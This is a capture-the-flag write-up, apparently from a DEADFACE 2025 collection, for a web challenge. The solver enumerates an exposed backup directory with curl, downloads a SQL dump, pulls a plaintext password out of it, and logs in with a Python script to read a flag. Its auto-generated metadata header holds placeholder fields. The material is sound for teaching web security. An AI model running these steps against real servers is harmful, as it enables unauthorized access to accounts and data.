---
title: "Goblin Hoard – DEADFACE CTF"
contest: "deadfaceCTF-2025-Writeups"
year: "2025"
difficulty: "medium"
vuln_type: "web"
tags:
  - "WEB"
attack_chain: "curl -s http://env01.deadface.io:8888/backup/ → mkdir -p deadfaceCTF/web → **Discover exposed backup directory**"
key_payload: "curl -s http://env01.deadface.io:8888/backup/"
one_liner: "Goblin Hoard – DEADFACE CTF"
lesson: "|"
quality: "medium"
full_path: "deadfaceCTF-2025-Writeups-Goblin Hoard – DEADFACE CTF.full.md"
meta_path: "deadfaceCTF-2025-Writeups-Goblin Hoard – DEADFACE CTF.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "Goblin Hoard – DEADFACE CTF"
category: "web"
subcategory: "web"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 6
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/t4mpr/ctf-writeups/blob/main/deadfaceCTF-2025-Writeups/Web/goblin_hoard.md"
wp_author: "t4mpr"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（t4mpr-ctf-writeups）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: t4mpr-ctf-writeups"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# Goblin Hoard – DEADFACE CTF

# Goblin Hoard – DEADFACE CTF
**Category:** `WEB`
## Challenge Description
<img src="images/Goblin_hoard
.png" alt="Dis-connec-ted" width="200"/> 
> DEADFACE claims to have information about De Monne Financial's investments. See if you can see their investments.
>>Submit the flag as deadface{$#.##} 
>>> http://env01.deadface.io:8888
## Target
- URL: `http://env01.deadface.io:8888/`
- Goal: Retrieve the investment flag (`deadface{$#.##}`)

## Steps

1. **Discover exposed backup directory**
   ```bash
   curl -s http://env01.deadface.io:8888/backup/
   ```
   Output lists `demonne_backup_20251015.sql`.

2. **Download the SQL backup**
   ```bash
   mkdir -p deadfaceCTF/web
   curl -s http://env01.deadface.io:8888/backup/demonne_backup_20251015.sql \
        -o deadfaceCTF/web/demonne_backup_20251015.sql
   ```

3. **Extract credentials from the dump**
   ```bash
   head deadfaceCTF/web/demonne_backup_20251015.sql
   # Contains entries like:
   # INSERT INTO users VALUES(1,'jreed80','J0nnyR#ed80!',...);
   ```
   Notably, user `jreed80` with password `J0nnyR#ed80!`.

4. **Log in using retrieved credentials**
   ```bash
   python3 - <<'PY'
   import urllib.request, urllib.parse, http.cookiejar
   cj = http.cookiejar.CookieJar()
   opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
   opener.open('http://env01.deadface.io:8888/login',
               urllib.parse.urlencode({'username':'jreed80',
                                       'password':'J0nnyR#ed80!'}).encode())
   html = opener.open('http://env01.deadface.io:8888/dashboard').read().decode()
   open('deadfaceCTF/web/dashboard_jreed80.html','w').write(html)
   PY
   ```

5. **Parse investment value from dashboard**
   ```bash
   grep -n 'Investments' -n deadfaceCTF/web/dashboard_jreed80.html
   # ... <div class="amount">$128,493.56</div>
   ```

6. **Submit flag**
   ```
   deadface{$128493.56}
   ```

## Artifacts
- `deadfaceCTF/web/demonne_backup_20251015.sql`
- `deadfaceCTF/web/dashboard_jreed80.html`

These contain the credentials and the authenticated dashboard output for verification.
